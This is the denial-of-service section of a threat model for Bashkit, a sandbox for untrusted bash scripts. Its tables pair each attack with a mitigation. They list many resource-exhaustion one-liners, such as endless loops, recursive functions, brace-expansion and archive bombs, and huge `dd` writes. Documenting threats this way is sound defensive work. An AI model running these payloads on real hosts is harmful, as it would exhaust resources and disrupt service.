# Threat Model

Bashkit is designed to execute untrusted bash scripts safely in virtual environments.
This document describes the security threats we address and how they are mitigated.

**See also:**
- [API Documentation](https://docs.rs/bashkit) - Full API reference
- [Custom Builtins](./custom_builtins.md) - Extending Bashkit safely
- [Compatibility Reference](./compatibility.md) - Supported bash features
- [Logging Guide](./logging.md) - Structured logging with security (TM-LOG-*)

## Overview

Bashkit assumes all script input is potentially malicious. The virtual environment prevents:

- **Resource exhaustion** (CPU, memory, disk)
- **Sandbox escape** (filesystem, process, privilege)
- **Information disclosure** (secrets, host info)
- **Network abuse** (exfiltration, unauthorized access)

## Threat Categories

### Denial of Service (TM-DOS-*)

Scripts may attempt to exhaust system resources. Bashkit mitigates these attacks
through configurable limits.

**Memory Exhaustion:**

| Threat | Attack Example | Mitigation | Status |
|--------|---------------|------------|--------|
| Large input (TM-DOS-001) | 1GB script | `max_input_bytes` limit (10MB) | MITIGATED |
| Output flooding (TM-DOS-002) | `yes \| head -n 1000000000` | Command limit stops loop | MITIGATED |
| Width-derived allocation (TM-DOS-103) | `printf x \| od -w1152921504606846976` | Reject widths above 65,536 bytes; stack-pad one numeric field; budget output capacity before fallible growth | MITIGATED |
| Pagination amplification (TM-DOS-137) | Long `pr -h` headers repeated on many short pages | Check the 16 MiB cap before every append; lease input, rows and output capacity before growth; borrow cells/page slices and retain date timestamps; charge input/work and poll cancellation/deadlines, including skipped pages | MITIGATED |
| Embedded CLI limit escalation (TM-DOS-139) | `markkit extract x --max-input-size 99999999999` | `markkit` limits can only be lowered below their defaults; `fetchkit` bodies capped by HTTP limits; `--ocr` refused | MITIGATED |
| Tree-walk memory (TM-DOS-140) | `find`, `du` or `rg` over a tree with millions of files | `FileSystem::walk` answers are bounded batches (10k entries) refilled as `find`/`du` descend; `rg` searches each file as it reads it without holding the text, charges it to the aggregate-input budget, stops at the first refusal and streams its walk; `ls -R` stops at the stdout limit | MITIGATED |
| Extraction outlives deadline (TM-DOS-143) | `markkit extract` on a huge document under a short exec timeout | markkit/fetchkit run off the async worker; their timeouts are capped at the remaining exec budget | MITIGATED |
| Root real mount drops limits (TM-DOS-144) | Writing past `filesystem_limits` with a host dir mounted at `/` | The root overlay keeps the configured `FsLimits` | MITIGATED |
| Variable explosion (TM-DOS-003) | `x=$(cat /dev/urandom)` | /dev/urandom returns bounded 8KB | MITIGATED |
| Array growth (TM-DOS-004) | `arr+=(element)` in loop | Command limit | MITIGATED |

**Filesystem Exhaustion:**

| Threat | Attack Example | Mitigation | Status |
|--------|---------------|------------|--------|
| Large file (TM-DOS-005) | `dd if=/dev/zero bs=1G count=100` | `max_file_size` limit | MITIGATED |
| Many files (TM-DOS-006) | Create 1M files | `max_file_count` | MITIGATED |
| Zip bomb (TM-DOS-007) | `gunzip bomb.gz` | Decompression limit | MITIGATED |
| Archive allocation-before-check (TM-DOS-102) | Tiny gzip/bzip2 input expands before quota accounting | Check size/ratio and lease live bytes before output-buffer growth | MITIGATED |
| Tar bomb (TM-DOS-008) | `tar -xf bomb.tar` | FS limits | MITIGATED |
| Recursive copy (TM-DOS-009) | `cp -r /tmp /tmp/copy` | FS limits | MITIGATED |
| Append flood (TM-DOS-010) | `while true; do echo x >> f; done` | FS + loop limits | MITIGATED |
| RealFs append memory exhaustion (TM-DOS-105) | Tiny append to a large writable host file | Add to the file in place, and cut a write that failed off again | MITIGATED |
| RealFs whole-file read memory exhaustion (TM-DOS-148) | Whole-file reads can allocate before command-level resource accounting | Check the opened file size before allocating and cap each whole-file read at `FsLimits::max_file_size` (default 10 MB) in both mount modes; larger files are read in 64 KiB parts, charged to `max_aggregate_input_bytes` | MITIGATED |
| Embedded runtime VFS reads (TM-DOS-150) | File reads and directory listings can allocate while the VM is suspended | Reserve storage against runtime memory and shared request limits before reading and meter the returned values | MITIGATED |
| Lazy filesystem fetch amplification (TM-DOS-159) | A script over a [`LazyFs`] mount walks a large remote tree, invents paths or re-reads oversized files | Only declared paths reach the provider; entry names are validated; listings (100k entries each, 1M cached) and content (`FsLimits`) are bounded with eviction; declared oversize files are refused before fetching; concurrent first reads share one call; the execution deadline drops pending calls | MITIGATED |
| Deep Agents VFS search amplification (TM-DOS-113) | Dense matching files or a broad recursive `grep`/`glob` bypass shell execution limits and amplify into host objects | Grep caps results at 1,000 matches and 100 KB of matched text; line scans stream; every direct walk carries a per-operation deadline, 10,000-file and 10 MB traversal budget, and a cancellation flag the async workers set | **MITIGATED** |
| Symlink loops (TM-DOS-011) | `ln -s /a /b; ln -s /b /a` | At most 40 links per lookup, then "Too many levels of symbolic links" | MITIGATED |
| Deep dirs (TM-DOS-012) | `mkdir -p a/b/c/.../z` (1000 levels) | `max_path_depth` (100) | MITIGATED |
| Long filenames (TM-DOS-013) | 10KB filename | `max_filename_length` (255) + `max_path_length` (4096) | MITIGATED |
| Many dir entries (TM-DOS-014) | 1M files in one dir | `max_file_count` | MITIGATED |
| Unicode path attacks (TM-DOS-015) | RTL override in filename | `validate_path()` rejects control/bidi chars | MITIGATED |
| TOCTOU append (TM-DOS-034) | Concurrent appends bypass limits | Single write lock | **FIXED** |
| OverlayFs upper-only check (TM-DOS-035) | `check_write_limits()` ignores lower layer | Combined limit accounting | **MITIGATED** |
| DEBUG trap recursive amplification (TM-DOS-145) | Commands in a DEBUG/ERR trap recursively trigger traps | Suppress trap re-entry with the per-interpreter `in_trap` guard | **FIXED** |
| OverlayFs double-count (TM-DOS-036) | `compute_usage()` counts overwritten files | Subtract overrides | **MITIGATED** |
| OverlayFs chmod CoW bypass (TM-DOS-037) | chmod writes to unlimited upper | Route through `check_write_limits()` | **MITIGATED** |
| OverlayFs incomplete whiteout (TM-DOS-038) | `rm -r` misses lower children | Check ancestor whiteouts | **MITIGATED** |
| Missing validate_path (TM-DOS-039) | VFS methods skip path checks | Add to all methods | **MITIGATED** |
| 32-bit truncation (TM-DOS-040) | `u64 as usize` on 32-bit | `usize::try_from()` | **MITIGATED** |
| OverlayFs symlink bypass (TM-DOS-045) | Unlimited symlink creation | Add `check_write_limits()` | **MITIGATED** |
| MountableFs no validation (TM-DOS-046) | Mounted FS skips `validate_path()` | Add to all methods | **MITIGATED** |
| Copy skip limit check (TM-DOS-047) | Copy overwrites without limit check | Always `check_write_limits()` | **MITIGATED** |
| Rename overwrites dirs (TM-DOS-048) | File over directory orphans children | Reject per POSIX | **MITIGATED** |

**Loops and CPU:**

| Threat | Attack Example | Mitigation | Status |
|--------|---------------|------------|--------|
| While true (TM-DOS-016) | `while true; do :; done` | Loop limit (10K) | MITIGATED |
| For loop (TM-DOS-017) | `for i in $(seq 1 inf)` | Loop limit | MITIGATED |
| Nested loops (TM-DOS-018) | Double for loop | `max_total_loop_iterations` (1M) | MITIGATED |
| Command flood (TM-DOS-019) | 100K sequential commands | Command limit (10K) | MITIGATED |
| Long computation (TM-DOS-023) | Complex awk/sed regex, including repeated awk and `[[ =~ ]]` operands | Linear-time engine; bounded runtime regex caches; timeout (30s) | MITIGATED |
| Regex backtrack (TM-DOS-025) | `grep "a](*b)*c" file` | Regex crate limits | PARTIAL |
| AWK unbounded loops (TM-DOS-033) | `BEGIN { while(1){} }`, nested loops, deep recursion | Per-loop and whole-program loop caps from `ExecutionLimits`, call-depth cap; all fatal (exit 2) | MITIGATED |
| awk commands (TM-DOS-128) | `system()`, `print \| cmd` or `cmd \| getline` in a loop | Each command runs as `sh -c` in the sandbox shell under the session's command budget and timeout; awk's loop, output and getline caps still apply | MITIGATED |
| Command hash table growth (TM-DOS-129) | `hash -p FILE name...` retains arbitrary path copies; many distinct PATH commands | Names, paths and entry metadata own live-byte budget leases before allocation; persistent entries are charged again for each execution and forks share their payloads. The table also holds at most 512 entries; assigning `PATH` empties it | MITIGATED |
| Array and arithmetic reports (TM-DOS-130) | `$((` nested in arithmetic, many `${a[-9]}` reads, huge `${!r}` target | 32 nesting levels; warnings capped at 64 KiB per command; indirect target echoed truncated to 256 chars | MITIGATED |
| History files (TM-DOS-131) | `history -a` loops, huge `$HISTSIZE`, giant `$HISTFILE` | History list bounded by `max_history_entries`/`max_history_bytes`; `$HISTFILE` reads refused past `max_input_bytes`; VFS only | MITIGATED |
| Completion specs and bindings (TM-DOS-132) | `complete`/`bind` in a loop | 1024 specs (64 KiB each) and 1024 binding changes (4 KiB each) per interpreter; never shared between instances | MITIGATED |
| Prompt recursion (TM-DOS-133) | `x='${x@P}'; echo "${x@P}"`, mutual cycles or substitution-mediated cycles | Cumulative prompt depth capped at `min(max_ast_depth, 8)`; shared work, aggregate input, cancellation and deadline checks on each prompt; descendant shells inherit depth | MITIGATED |
| Indirect operand recursion (TM-DOS-135) | Indirect target text reinterpreted as an operator/default operand | Admission and parameter parsing share an exact-reference scanner for nested brackets, braces, quotes, and escapes; indirect reparses inherit request work/cancellation and enclosing substitution depth | MITIGATED |

**Stack Overflow / Recursion:**

| Threat | Attack Example | Mitigation | Status |
|--------|---------------|------------|--------|
| Function and signal-trap recursion (TM-DOS-020) | `f() { f; }; f` or `trap 'kill -USR1 $$' USR1; kill -USR1 $$` | Functions, source, child shells and trap handlers share one depth limit of 16 by default, which hosts can raise to at most 100 (16 on wasm), plus a dedicated trap-nesting cap of 3 that trips first on small stacks; nested exhaustion is skipped with a diagnostic and the first trip fails the exec as a resource-limit error, while handler logic failures never disturb the interrupted command (TM-DOS-030). Subprocess tests cover direct, mutual and mixed recursion on 2 MiB stacks | MITIGATED |
| Command sub depth (TM-DOS-021) | `$($($($())))` nesting | Inherited depth/fuel from parent | MITIGATED |
| Parser depth (TM-DOS-022) | `(((((...))))))` nesting | `max_ast_depth` + hard cap (100) | MITIGATED |
| Arithmetic depth (TM-DOS-026) | `$(((((...))))))` | `MAX_ARITHMETIC_DEPTH` (50) | MITIGATED |
| Builtin parser/value depth (TM-DOS-027) | Deeply nested awk/jq/expr/test/find/SQL/Python, including generated jq values and awk field-operand unary chains | Shared `MAX_AWK_PARSER_DEPTH` (100) across every recursive awk expression path; jq input depth 100 and value depth 100, checked at construction, child attachment and before `fromjson` descent, bounding traversal and cleanup; a jq program nests at most 2,000 levels (200 on wasm); `expr`, `test` and `find` nest at most 200 levels; awk, jq, SQLite and Monty run on a stack of their own | MITIGATED |
| Long conditions and chained prefixes (TM-DOS-163) | Thousands of terms in `[[ ]]`, `command command …` or `time time …` overflow the native stack | Terms are evaluated in a loop; prefixes have a depth limit | MITIGATED |
| Collect dirs recursion (TM-DOS-049) | Deep VFS tree | Mitigated by `max_path_depth` | MITIGATED |
| Python read-only self-mount recursion (TM-DOS-118) | `bash.mount("/", bash.fs(), read_only=True)` hides the live filesystem identity behind a wrapper | Python validates the resolved filesystem identity before wrapping it | MITIGATED |
| find traversal amplification (TM-DOS-121) | `find -L` over a symlink cycle, unbounded `-exec ... {} +` batches, or `*`-heavy `-name` patterns | Canonical-path loop detection with a 40-hop symlink cap, budget-charged directory listings, capped output, batches flushed every 4096 paths, linear-time glob matching | MITIGATED |
| Background job flooding (TM-DOS-122) | `while :; do sleep 99 & done` holds unbounded concurrent interpreters | `max_background_jobs` (64 default, 16 hardened) caps live jobs; extra `&` fails like bash's fork EAGAIN; jobs share the session budget, timeout and cancellation; every job is reaped when `exec()` returns | MITIGATED |

`join` matching-row products (TM-DOS-138) use shared-budget storage for
input decoding, parsed rows/fields/keys and generated output. Output growth and
its byte-stream copy are admitted before allocation. Parsing, key grouping and
each emitted field charge work and poll cancellation/deadlines, including
suppressed groups. Budget failures propagate as resource-limit errors. The
stdout capture limit remains downstream of pipelines and redirects.

**Parser and Arithmetic:**

| Threat | Attack Example | Mitigation | Status |
|--------|---------------|------------|--------|
| Parser hang (TM-DOS-024) | Malformed input | `parser_timeout` + `max_parser_operations` | MITIGATED |
| Diff DoS (TM-DOS-028) | `diff` on large unrelated files | LCS matrix cap (10M cells) | MITIGATED |
| Parser limit bypass (TM-DOS-030) | eval/source ignore limits | `Parser::with_limits()` | **FIXED** |
| Arithmetic overflow (TM-DOS-029) | `$(( 2 ** -1 ))` | Use wrapping arithmetic | **MITIGATED** |
| ExtGlob blowup (TM-DOS-031) | `+(a\|aa)` exponential | Depth limit plus a shared per-match step budget | **MITIGATED** |
| Tokio runtime exhaustion (TM-DOS-032) | Rapid `execute_sync()` calls | Shared runtime | **MITIGATED** |
| Brace range OOM (TM-DOS-041) | `{1..999999999}` | Cap range size | **MITIGATED** |
| Brace combinatorial (TM-DOS-042) | `{1..100}{1..100}{1..100}` | Cap total expansion | **MITIGATED** |
| Compound assign overflow (TM-DOS-043) | `((x+=1))` with x=i64::MAX | `wrapping_*` ops | **MITIGATED** |
| Lexer stack overflow (TM-DOS-044) | ~50 nested `$()` in quotes | Shared AST depth, heap-owned child parsers, outlined nonrecursive parser frames | **MITIGATED** |
| parse_word_string limits (TM-DOS-050) | Parameter expansion ignores limits | Propagate limits | **MITIGATED** |
| Removed YAML helper parser (TM-DOS-051) | Former custom parser recursed over indentation | Parser deleted; yq uses TM-DOS-101 controls | **REMOVED** |
| Template engine recursion (TM-DOS-052) | Nested `{{#if}}`/`{{#each}}` overflow | Add depth limit | **MITIGATED** |
| Template output explosion (TM-DOS-053) | `{{#each}}` on large array | Bounded by `max_file_size` | MITIGATED |
| glob ExtGlob blowup (TM-DOS-054) | `glob --files "+(a\|aa)"` | Same as TM-DOS-031 | **MITIGATED** |
| split file count (TM-DOS-055) | `split -l 1 bigfile` | FS `max_file_count` limit | MITIGATED |
| source self-recursion (TM-DOS-056) | Script that sources itself | Track source depth | **MITIGATED** |
| sleep bypasses timeout (TM-DOS-057) | `sleep N` ignores `ExecutionLimits::timeout` | Host-backed timeout, on the instance's timer if the embedder supplies one; with no timer (wasm with no JS host), a blocking sleep stops at the nearest timeout | **MITIGATED** |
| Interactive terminal flooding (TM-DOS-119) | Unbounded type-ahead, undrained output, or a `vi` buffer grown by pastes | Caps on unread input (1 MiB), retained output (4 MiB), scrollback (1000 rows), transcript (1 MiB), line length, `vi` buffer (8 MiB) and undo history; `:w` goes through VFS limits | MITIGATED |
| Input wait vs. timeout (TM-DOS-120) | Abusing the keyboard-wait exclusion to run work past the deadline | Only time blocked reading the terminal is excluded; CPU work and `sleep` still count | MITIGATED |
| Concurrent pipeline amplification (TM-DOS-124) | An endless loop piped into `head`, a producer whose reader quit, or recursive pipelines `f() { f \| f; }` | 4 KiB pipes with backpressure; a writer whose reader is gone ends with 141 (SIGPIPE); streaming nesting counts toward `max_subshell_depth` and falls back to sequential stages past 4 levels; stages share the session budget, timeout and cancellation; producers atomically claim the shared job cap before construction, borrow the AST and lease owned fork storage/future layouts before allocation | MITIGATED |
| make amplification (TM-DOS-126) | Exponential recursive variables, self-including makefiles, deep `$(MAKE)` recursion, huge graphs | Expansion depth 200 and 4 MiB per expansion; substitution checks its exact size before construction, with shared capacity leases retained by expanded values and work/deadline checkpoints while matching and copying; include depth 16; target, query and glob caps per run; `$(MAKE)` stops at level 4; recipes run under the session budget and timeout | MITIGATED |
| Random generator amplification (TM-DOS-123) | `openssl rand` asked for gigabytes | Requests capped at 1 MiB; fixed-size `uuidgen`/`$SRANDOM` | MITIGATED |
| Child-shell recursion (TM-DOS-125) | Script that re-runs itself via `sh` or `./s.sh` | Child shells count against function depth, max 8 nested | MITIGATED |
| Re-entry recursion (TM-DOS-141) | `f(){ eval f; }`, `compgen -C`, `fc`, PROMPT_COMMAND re-entering the interpreter | Each re-entry counts against function depth, max 8 nested | MITIGATED |
| Stack exhaustion from combined nesting (TM-DOS-142) | Nested compounds inside recursion inside `eval` overflow a 2 MiB worker stack | Command polls grow the stack on the heap when it runs low (`stacker`); depth caps bound the total | MITIGATED |
| Experimental compiled-region limit bypass (TM-DOS-147) | Optional compilation or execution skips resource checks or retains storage after cancellation | Execution/invocation-owned plans admit bounded storage and exact control-block capacities before allocation; function return/error/cancellation refunds plan storage. Shared orchestration preserves traps/routing/flow and compiled clauses recheck dynamic state; native commands and loops retain shared limits and cancellation/deadline checks. Native fault-injection, reservation-refund and interrupted-execution tests plus differential fuzzing cover the backend | MITIGATED |
| Pattern substitution (TM-DOS-127) | `${x//*a*/b}` over a long value | Globs run as a size-capped linear-time regex; extglob search capped at 10,000 attempts | MITIGATED |
| Unbounded builtin output (TM-DOS-058) | `seq 1 1000000` produces 1M lines | `max_stdout_bytes`, and `max_seq_lines`, `max_seq_output_bytes`, `max_awk_output_bytes` for one command | **MITIGATED** |
| Silent truncation at builtin caps (TM-DOS-109) | `seq 200000`, an awk loop past its cap, or an oversized `sprintf` expression returns incomplete output with exit 0 | Caps report `<cmd>: <what> limit (<N>) exceeded` on stderr and exit non-zero; awk caps and formatting errors are fatal | **MITIGATED** |
| Syntax diagnostic amplification (TM-DOS-136) | A multiline unexpected token and long `bash -c` ARG0 multiply diagnostic storage before stderr capture | Unexpected-token messages and complete syntax reports are capped at 1 KiB during construction; overflow stops formatting and appends `[diagnostic truncated]`. Short reports retain Bash text and syntax-error exit status | **MITIGATED** |
| In-builtin memory growth (TM-DOS-110) | `awk 'BEGIN { s = "x"; while (1) s = s s }'` or `jq -n '"x" \| until(false; . + .)'` allocates until the host aborts | awk checks each string against a 16 MiB cap before allocating it, caps `$N` field indexes, and caps total variable memory at `max_live_intermediate_bytes` (fatal, exit 2). jq meters every live string, array and object against the same limit and fails before growing (exit 5); non-emitting jq loops and pure recursion stop at the timeout; non-tail recursion hits a live-context ceiling (2,000, 64 on wasm) before host stack exhaustion | **MITIGATED** |
| Arrays bypass the retained-memory budget (TM-DOS-114) | Ten array slots each holding a 4 MiB string retain ~40 MB past the 10 MB variable-byte budget | Array keys and values charge `max_total_variable_bytes` alongside scalars, are released on unset/replacement/scope pop, and an over-budget write fails execution. Pending indexed compound-assignment keys, values, fields and containers also hold shared intermediate-memory leases, including repeated subscripts | **MITIGATED** |
| `$(<file)` resource-accounting bypass (TM-DOS-115) | Repeated file-read substitutions skip command limits and accumulate file contents during argument expansion | Optimized reads charge command, session-command, and work budgets; file and accumulated substitution bytes hold live-intermediate leases | **MITIGATED** |
| Silent scalar assignment rejection (TM-DOS-111) | A variable write over the byte or count limit is dropped while the script exits 0 | The first rejected write fails execution with a memory-limit error; a later exec can reuse the session | **MITIGATED** |
| AWK `close()` recycles getline read quotas (TM-DOS-116) | `getline x < file; close(file)` in a loop reloads the same large VFS file while retained-cache accounting returns to zero | Every cache miss charges the shared aggregate-input and work budgets before decoding the file; `close()` still releases retained cache bytes but cannot refund either charge | **MITIGATED** |
| Diagnostic prefix amplification (TM-DOS-103) | A long child-shell `$0` repeated across builtin error lines multiplies stderr before capture limits apply | Diagnostic names show at most 1,024 UTF-8 bytes without changing `$0`; rewritten bytes and cached text acquire shared memory leases before fallible growth, retain them through routing, and check work, cancellation and deadlines. Exhaustion aborts the request, including redirected or streamed diagnostics | **MITIGATED** |
| `sed r` output amplification (TM-DOS-112) | `sed 'r FILE' FILE` re-emits the whole file after every input line, growing output quadratically inside the engine | Every sed sink leases from `max_live_intermediate_bytes` before growing; a refused lease is `sed: <error>` with exit 1. The stdout *capture* cap is deliberately not a sink limit, since sed output is often piped onward or redirected to a file | **MITIGATED** |
| Newline-dense head/tail input (TM-DOS-117) | A small line selection over a newline-dense file builds an offset for every line | Line selection scans from the nearest end and stores no per-line offset collection | **MITIGATED** |
| Param expansion bomb & `env` variable budget (TM-DOS-059) | `${x//a/bigstring}` multiplicative amplification, `env NAME=VAL` bypassing `max_total_variable_bytes`, or `$_` tracking bricking recovery commands | `max_total_variable_bytes` + `max_stdout_bytes`; `env` enforces variable/env memory budgets; `$_` uses best-effort budget updates so `echo`/`unset` stay runnable | **MITIGATED** |
| Sparse array huge-index (TM-DOS-060) | `arr[999999999]=x` | HashMap storage; `max_array_entries` | MITIGATED |
| Snapshot restore bypasses function/parser limits (TM-DOS-061) | Crafted snapshot with oversized/deep function bodies | Re-parse restored function source under current limits; re-check function memory budget | MITIGATED |
| Persistent fd exhaustion (TM-DOS-063) | `exec N>/tmp/f` across many `N` values, or `cmd {v}>/tmp/f` in a loop | `max_file_descriptors` caps custom persistent descriptors | MITIGATED |
| Unbounded `TerminalSize` OOM (TM-DOS-151) | `TerminalSize::new(u16::MAX, u16::MAX)` or struct-literal resize allocates multi-GB `vt100::Parser` grids outside `ExecutionLimits` | Clamp dimensions to `2..=512` in `TerminalSize::new` and `1..=512` inside `Tty::new`/`Tty::resize` | **FIXED** |
| Arithmetic assign/ternary & operand expansion stack overflow (TM-DOS-152) | Deep `a=a=...`, `1?1:...`, or `${a:-${b:-...}}` overflows the worker stack | Guard `ArithEval::assign`/`cond`, bound `Parser::read_brace_operand`, cap `operand_expand_depth` (`<= 32`) + charge `ExecutionBudget`, and reset depth counters in `reset_transient_state` | **FIXED** |
| Forked job/coproc/pipeline counter bypass (TM-DOS-153) | `&` jobs, coprocs, or streaming pipelines run with cloned counters and bypass `max_commands`/`max_total_loop_iterations`/`SessionLimits` | Share command, total-loop, and session counters via `Arc<SharedCounters>` atomics across `fork_for_job()` | **FIXED** |
| Pre-budget OOMs, snapshot bombs, parser fuel/backtick DoS & builtin caps (TM-DOS-154) | Zero-padded brace ranges, glob blowups, cubic `glob_bracket_regex`, `>(cmd)` pipes, snapshot chunk/dir/symlink bombs & strict v1 restore, recursive backtick probing, sibling `$(...)` fuel reset, and builtin `seq`/`parallel`/`rg -P`/`vi`/`sed`/`make`/`template` amplification | Enforce pre-allocation caps, linear scans, bounded caches, strict snapshot policy, shared parser fuel, inline timeout, single-pass `parallel`, `rg -P` DFA/size limits, and saturating range math | **FIXED** |
| TypeScript (ZapCode) nesting/generator/VM panic & write metering (TM-DOS-155) | `if(a)1;else if(b)1;...` nesting bypass, recursive generator `.next()`, `JSON.parse`/UTF-8 `slice`/`...rest`/`i64::MIN % -1` panics, or unmetered `writeFile` | Preserve `if_chain` across `;` before `else`, enforce `check_stack` + `MAX_GENERATOR_DEPTH = 64`, restore stack depth on snapshot resume, bound `rewrite_typescript_access`, enter `VmWindow` in `handle_write_file`, and fix panics/reservations | **FIXED** |
| JQ `stderr_out`, `?//` blowup, `BigInt` OOM, O(N²) map/lookbehind & `$ENV` leak (TM-DOS-156) | Uncapped `stderr_out`, quadratic `?//`, `BigInt` squaring, `isize::MIN.abs()` overflow, O(N²) map/lookbehind, or shell-local `$ENV` exposure | Cap `stderr_out`, `?//` alternatives/size, and `BigInt` bits (`<= 65,536`); use `checked_abs`/`HashMap`/backward `ByteCharMap`; tick meter in regex loops; populate `$ENV` from `ctx.env` only | **FIXED** |
| SQLite page growth, `.read` bypass, `pragma_*` TVF & UTF-8 panic (TM-DOS-157) | Unbounded `:memory:` growth, `.read` fan-out, `SELECT * FROM pragma_*`, `\x0b` whitespace bypass, or multi-byte UTF-8 `pragma_name` panic | Apply `PRAGMA max_page_count`, enforce cumulative `.read` script/statement/work budgets, clamp `max_duration` to deadline, block `pragma_*` TVFs, treat `0x0b` as whitespace, and slice bytes in `pragma_name` | **FIXED** |
| CPython WASM slot hang, `poll_oneoff` overflow, uptime/redirect leaks & Monty `re` caps (TM-DOS-158) | Busy slot hang, `u64::MAX` `poll_oneoff` panic, host uptime leak, HTTPS->HTTP `Authorization`/cookie leak, or Monty `re.sub`/`re.escape` DoS | Timeout `slots.acquire()`, clamp `poll_oneoff` with `checked_add`, anchor `CLOCK_MONOTONIC` per invocation, compare `(scheme, host, port)` & drop `extra_cookies` cross-origin, and add Monty `re.sub` time checks + `re.escape` preflight | **FIXED** |
| Java binding root without quotas (TM-DOS-160) | A script fills the Java binding's default in-memory root | The guest enforces `FsLimits` on every mutation: the profile's on the default root, only the explicitly set ones on a caller-supplied root | MITIGATED |
| Java JDK transport client per connect timeout (TM-DOS-161) | A script varies `--connect-timeout` to start many `HttpClient` selector threads | Connect timeouts round down to one of nine buckets, one client each | MITIGATED |
| `bc` big-number exhaustion (TM-DOS-162) | `9^9^9` or deeply nested parentheses ask for unbounded digits, memory or stack | Caps on digits, scale, nesting, variables and output, plus work charged by operand size | MITIGATED |
| jq evaluator threads (TM-DOS-164) | A script starts many `jq -n inputs`, or one that never ends | At most 32 threads per execution, with its memory, work and time limits; a thread ends with its command | MITIGATED |
| Nested extglob groups (TM-DOS-165) | `@($(@($(…` with quotes makes a script of 500 bytes take seconds and gigabytes to parse | Text inside a group is copied as written at each level, so it does not grow | MITIGATED |

**Configuration:**
```rust
use bashkit::{Bash, ExecutionLimits, FsLimits, InMemoryFs};
use std::sync::Arc;
use std::time::Duration;

# fn main() {
let limits = ExecutionLimits::new()
    .max_commands(10_000)
    .max_loop_iterations(10_000)
    .max_function_depth(16)
    .timeout(Duration::from_secs(30))
    .max_input_bytes(10_000_000);  // 10MB

let fs_limits = FsLimits::new()
    .max_total_bytes(100_000_000)  // 100MB
    .max_file_size(10_000_000)     // 10MB per file
    .max_file_count(10_000);

let fs = Arc::new(InMemoryFs::with_limits(fs_limits));
let bash = Bash::builder()
    .limits(limits)
    .fs(fs)
    .build();
# }
```

`dd conv=sync` uses checked padding arithmetic and rejects padded lengths above
its 64 MiB copy cap before allocation. Copied payload capacity is reserved through
`BudgetedBytes` against the shared live-memory budget and retained through output
handling, including discarded output. Stdout cached text shares that budget
(TM-DOS-003, TM-DOS-103).

**Additional DoS hardening:**

| Threat | Attack Example | Mitigation | Status |
|--------|---------------|------------|--------|
| jq file-binding amplification (TM-DOS-062) | Repeated `--rawfile`/`--slurpfile` of one max-size VFS file | `MAX_FILE_VAR_REQUESTS` + cumulative `MAX_FILE_VAR_BYTES` caps | MITIGATED |
| Heredoc suffix re-injection (TM-DOS-064) | Many `: <<E && : <<E …` on one line | Re-injected suffix charged to `max_parser_operations` fuel | MITIGATED |
| Command-substitution OOM (TM-DOS-088) | Deeply nested `$()` clones state | Dedicated `max_subst_depth` (default 32) | FIXED |
| Command-substitution stack overflow (TM-DOS-089) | ~20-30 nested `$()` levels | `Box::pin` expansion/subst caps per-level stack | FIXED |
| `shuf` range/repeat materialization (TM-DOS-090) | Huge `--input-range`/`--head-count` | Sample without full collection; reject oversized ranges | FIXED |
| SQLite `.dump` output bypass (TM-DOS-091) | `.dump` builds full string before the cap check | `bounded_append()` enforces `max_output_bytes` per row | FIXED |
| SQLite session cache retention (TM-DOS-149) | File-backed connections can retain memory between invocations | Limit each session to eight cached connections and discard connections after persistence errors | MITIGATED |
| Subshell snapshot amplification (TM-DOS-092) | Deeply nested `( … )` | `max_subshell_depth` counter (default 32) | MITIGATED |
| jq unbounded generator (TM-DOS-093) | `jq -n 'repeat(1)'` / `range(0;1e18)` | Cap output at `max_stdout_bytes`; poll deadline every 4096 values | FIXED |
| Persistent history memory DoS (TM-DOS-094) | Unbounded command history in long-lived instances | `ExecutionLimits` caps history entries/bytes/output | FIXED |
| Multi-component glob amplification (TM-DOS-095) | `/*/*/*/*` multiplies the candidate set at each component | Reject patterns deeper than `max_path_depth`; cap live candidates at `max_file_count` | FIXED |
| CLI host-stdin memory ingestion (TM-DOS-146) | An unbounded producer grows one-shot CLI stdin before execution | Read at most `MAX_STDIN_BYTES + 1`; reject over-cap input; `--no-stdin` opts out | FIXED |
| Aggregate budget refresh (TM-DOS-096) | Nest/mix parsers, pipelines, traversal, runtimes, archives, and callbacks to restart local ceilings | One poisoned request-scoped `ExecutionBudget` meters aggregate work/input/live bytes without replacing subsystem caps | MITIGATED |
| Tilde expansion amplification (TM-DOS-134) | Large `HOME`/`PWD`/`OLDPWD` repeated after assignment colons | Borrowed directories, checked pre-allocation live-byte reservations, byte-proportional work/deadline checks, and leases retained through assignment/field consumption; failures abort expansion | MITIGATED |
| Contradictory execution-profile limits (TM-DOS-097) | Host config silently requests ineffective or impossible limits | Validate profile cross-field invariants before `BashBuilder` accepts it | MITIGATED |
| Suspended host-call retention (TM-DOS-098) | Script repeats event-backed calls or host never resumes one | Capacity-one channel; an independently driven execution future keeps the deadline armed while parked and drops the timed-out session without another host poll; handle drop aborts the driver | MITIGATED |
| `time` report amplification (TM-DOS-099) | Attacker-controlled `-f` format expands repeatedly or targets the VFS with `-o` | Incremental rendering is capped by the stderr limit before emission or file replacement | MITIGATED |
| jq control normalization amplification (TM-DOS-100) | Literal controls expand sixfold as `\u00XX` | Charge single-pass work and lease live bytes before allocation growth | MITIGATED |
| yq structured-data amplification (TM-DOS-101) | Deep/multi-document YAML or JSON, runaway filters, expanded output | Parser depth and 4096-document caps, aggregate budgets, shared jaq work/deadline/output limits, final render cap | MITIGATED |
| Archive decoder pre-allocation (TM-DOS-102) | Compressed output grows before memory checks | Validate and charge each decoder chunk before reserve/copy | MITIGATED |
| Post-allocation charging (TM-DOS-103) | Archive/compression buffers, tar file-list names, or standard-stream operands grow before their live-byte check | Owning budget-aware string/vector/byte builders charge before reserve, roll back errors, and release on drop; tar file lists also lease raw reads and charge per-line work. Standard-stream captures enforce stdout/stderr ceilings before write/append and combined collection, retain byte/text leases through redirects/hooks, and check work/cancellation/deadlines on every write. Wrapper-owned stdin/copy storage is also admitted | MITIGATED |
| Pipeline stderr aggregation (TM-DOS-104) | Many stderr-producing pipeline stages accumulate past the output cap | Stop appending at `max_stderr_bytes` and propagate the truncation flag to the result | MITIGATED |
| Zip creation pre-allocation (TM-DOS-106) | Recursive inputs and encoded output allocate before live-memory checks | Collect paths only, lease file sizes before VFS reads, and encode through a budget-aware byte buffer | MITIGATED |
| Analysis command-name validation (TM-DOS-107) | A huge comment before thousands of commands makes validation rescan the source per command | Index source character positions once, then binary-search each name | MITIGATED |
| CLI host-stdin read stalls (TM-DOS-108) | A producer holds the one-shot CLI's stdin open without reaching EOF or the byte cap | Read stdin on a dedicated thread and bound the wait with the selected execution timeout | MITIGATED |
### Sandbox Escape (TM-ESC-*)

Scripts may attempt to break out of the sandbox to access the host system.

**Filesystem Escape:**

